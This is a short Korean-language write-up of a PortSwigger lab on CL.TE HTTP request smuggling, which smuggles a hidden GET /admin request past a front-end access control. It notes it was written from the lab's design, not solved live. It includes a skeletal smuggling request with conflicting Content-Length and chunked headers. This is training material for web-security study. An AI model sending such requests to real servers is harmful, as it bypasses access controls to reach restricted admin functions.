# HTTP 요청 스머글링으로 프론트엔드 보안 통제 우회하기 (CL.TE)

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

CL.TE로 프론트엔드 보안 통제(예: /admin 차단)를 우회한다.

## 풀이

숨긴 요청으로 백엔드에 직접 /admin을 보낸다.

```
POST / HTTP/1.1
Content-Length: ...
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
...
```

## 포인트

- 프론트는 첫 요청만 보고 통과시키고, 백엔드가 숨긴 /admin을 처리.
